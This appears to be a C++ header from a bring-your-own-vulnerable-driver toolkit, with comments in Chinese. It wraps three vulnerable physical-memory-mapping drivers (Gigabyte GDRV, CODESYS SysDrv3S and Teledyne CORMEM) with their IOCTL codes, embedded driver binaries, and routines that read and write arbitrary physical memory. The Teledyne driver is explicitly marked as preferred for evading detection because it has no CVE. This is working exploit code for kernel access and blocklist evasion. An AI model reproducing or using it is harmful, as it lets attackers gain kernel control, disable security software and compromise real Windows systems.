// MapMem.h - MAPMEM.SYS 系（NT 3.51 DDK 1993 示例驱动衍生）BYOVD provider
//
// Gigabyte GDRV / CODESYS SysDrv3S / Teledyne CORMEM 都是同一个 MAPMEM.SYS 内核
// 示例驱动的衍生品，接口几乎一致：
//   - Map 请求 = MAPMEM_PHYSICAL_MEMORY_INFO（24 字节）：
//       { InterfaceType, BusNumber, BusAddress(8B), AddressSpace, Length }
//   - Map 输出 = PVOID（8 字节，映射后的用户态虚拟地址）
//   - Unmap 请求 = PVOID（8 字节）
//   - 读写模式 = 「页对齐 + 页内 offset」（supCalcPhysMapParams），
//     与 inpoutx64(RedFox) 相同，映射返回页对齐基址，非对齐需手动加 offset。
//
// 关键：GDRV 的 VirtualToPhysical(IOCTL_GDRV_VIRTUALTOPHYSICAL) 被 KDU 明确标注
// 「RED ALERT: GDRV always truncates physical address to 4 bytes, DO NOT USE」。
// 因此这三个驱动必须走「低 1MB 物理内存找 CR3 → 4 级 page walk」路径，
// 这正是 WinIoPhysMapBase 已实现的骨架，本文件只需实现 Map/Unmap。
//
// 参考 KDU：mapmem.cpp / mapmem.h（(C) AUTHORS）
#pragma once

#include "WinIoPhysMapBase.h"

namespace receipt {

// ============ MAPMEM 物理映射（页对齐 + offset，24 字节请求，输出 PVOID） ============
struct MapMemBase : WinIoPhysMapBase {
    // MAPMEM_PHYSICAL_MEMORY_INFO（24 字节，NT 3.51 DDK 布局）
    struct MapMemPhysInfo {
        uint32_t InterfaceType;   // 0
        uint32_t BusNumber;       // 0
        uint64_t BusAddress;      // pageBase
        uint32_t AddressSpace;    // 0
        uint32_t Length;          // mapSize
    };

    // 子类覆写这两个 IOCTL
    virtual uint32_t mapIoctl() const = 0;
    virtual uint32_t unmapIoctl() const = 0;

    void* MapPhysicalMemory(uint64_t pa, uint32_t size, HANDLE* section, void** refObj) override {
        *section = nullptr;
        *refObj = nullptr;
        uint64_t pageBase = pa & ~0xFFFULL;
        uint64_t offset = pa - pageBase;
        uint64_t mapSize = offset + size;

        MapMemPhysInfo req{};
        req.BusAddress = pageBase;
        req.Length = static_cast<uint32_t>(mapSize);

        void* mapped = nullptr;
        DWORD ret = 0;
        if (!DeviceIoControl(device_, mapIoctl(), &req, sizeof(req), &mapped, sizeof(mapped), &ret, nullptr))
            return nullptr;
        return mapped;
    }

    void UnmapPhysicalMemory(void* mapped, HANDLE section, void* refObj) override {
        (void)section;
        (void)refObj;
        void* base = mapped;
        DWORD ret = 0;
        DeviceIoControl(device_, unmapIoctl(), &base, sizeof(base), nullptr, 0, &ret, nullptr);
    }

    // 覆写读写：Map 返回页对齐映射，非对齐地址需加页内 offset。
    bool ReadPhysicalMemory(uint64_t pa, void* buffer, uint32_t size) {
        if (size == 0) return true;
        uint64_t pageBase = pa & ~0xFFFULL;
        uint64_t offset = pa - pageBase;
        HANDLE section; void* refObj;
        void* mapped = MapPhysicalMemory(pageBase, offset + size, &section, &refObj);
        if (!mapped) return false;
        bool ok = false;
        __try {
            memcpy(buffer, reinterpret_cast<uint8_t*>(mapped) + offset, size);
            ok = true;
        } __except (EXCEPTION_EXECUTE_HANDLER) {
            ok = false;
        }
        UnmapPhysicalMemory(mapped, section, refObj);
        return ok;
    }

    bool WritePhysicalMemory(uint64_t pa, const void* buffer, uint32_t size) {
        if (size == 0) return true;
        uint64_t pageBase = pa & ~0xFFFULL;
        uint64_t offset = pa - pageBase;
        HANDLE section; void* refObj;
        void* mapped = MapPhysicalMemory(pageBase, offset + size, &section, &refObj);
        if (!mapped) return false;
        bool ok = false;
        __try {
            memcpy(reinterpret_cast<uint8_t*>(mapped) + offset, buffer, size);
            ok = true;
        } __except (EXCEPTION_EXECUTE_HANDLER) {
            ok = false;
        }
        UnmapPhysicalMemory(mapped, section, refObj);
        return ok;
    }
};

// ============ GDRV（Gigabyte，CVE-2018-19320） ============
struct GdrvProvider : MapMemBase {
    const wchar_t* name() const override { return L"GDRV (Gigabyte)"; }
    const wchar_t* devicePaths() const override { return L"\\\\.\\GIO\0"; }
    const wchar_t* blacklistLevel() const override { return L"CVE-2018-19320"; }
    const wchar_t* description() const override { return L"Gigabyte GDRV · MAPMEM 物理映射 · 通用平台 · 内嵌"; }

    uint32_t mapIoctl() const override { return 0xC3502004; }    // IOCTL_GDRV_MAP_USER_PHYSICAL_MEMORY
    uint32_t unmapIoctl() const override { return 0xC3502008; }  // IOCTL_GDRV_UNMAP_USER_PHYSICAL_MEMORY

    bool getDriverBytes(std::vector<uint8_t>& bytes, std::wstring& err) override {
        bytes = ReadEmbeddedDriver(L"Gdrv.sys");
        if (bytes.empty()) { err = L"未找到 Gdrv.sys"; return false; }
        err.clear();
        return true;
    }
};

// ============ SysDrv3S（CODESYS，CVE-2022-22516） ============
struct SysDrv3SProvider : MapMemBase {
    const wchar_t* name() const override { return L"SysDrv3S (CODESYS)"; }
    const wchar_t* devicePaths() const override { return L"\\\\.\\SysDrv3S\0"; }
    const wchar_t* blacklistLevel() const override { return L"CVE-2022-22516"; }
    const wchar_t* description() const override { return L"CODESYS SysDrv3S · MAPMEM 物理映射 · 通用平台 · 内嵌"; }

    uint32_t mapIoctl() const override { return 0x80002000; }    // IOCTL_MAPMEM_MAP_USER_PHYSICAL_MEMORY
    uint32_t unmapIoctl() const override { return 0x80002004; }  // IOCTL_MAPMEM_UNMAP_USER_PHYSICAL_MEMORY

    bool getDriverBytes(std::vector<uint8_t>& bytes, std::wstring& err) override {
        bytes = ReadEmbeddedDriver(L"SysDrv3S.sys");
        if (bytes.empty()) { err = L"未找到 SysDrv3S.sys"; return false; }
        err.clear();
        return true;
    }
};

// ============ CORMEM（Teledyne Sapera Memory Manager，无 CVE） ============
struct CormemProvider : MapMemBase {
    const wchar_t* name() const override { return L"CORMEM (Teledyne)"; }
    const wchar_t* devicePaths() const override { return L"\\\\.\\CORMEM\0"; }
    const wchar_t* blacklistLevel() const override { return L"无（抗检测优选）"; }
    const wchar_t* description() const override { return L"Teledyne Sapera Memory Manager · MAPMEM 物理映射 · 通用平台 · 内嵌"; }

    uint32_t mapIoctl() const override { return 0x0022200C; }    // IOCTL_CORMEM_MAPBUFFER
    uint32_t unmapIoctl() const override { return 0x00222010; }  // IOCTL_CORMEM_UNMAPBUFFER

    bool getDriverBytes(std::vector<uint8_t>& bytes, std::wstring& err) override {
        bytes = ReadEmbeddedDriver(L"Cormem.sys");
        if (bytes.empty()) { err = L"未找到 Cormem.sys"; return false; }
        err.clear();
        return true;
    }
};

} // namespace receipt
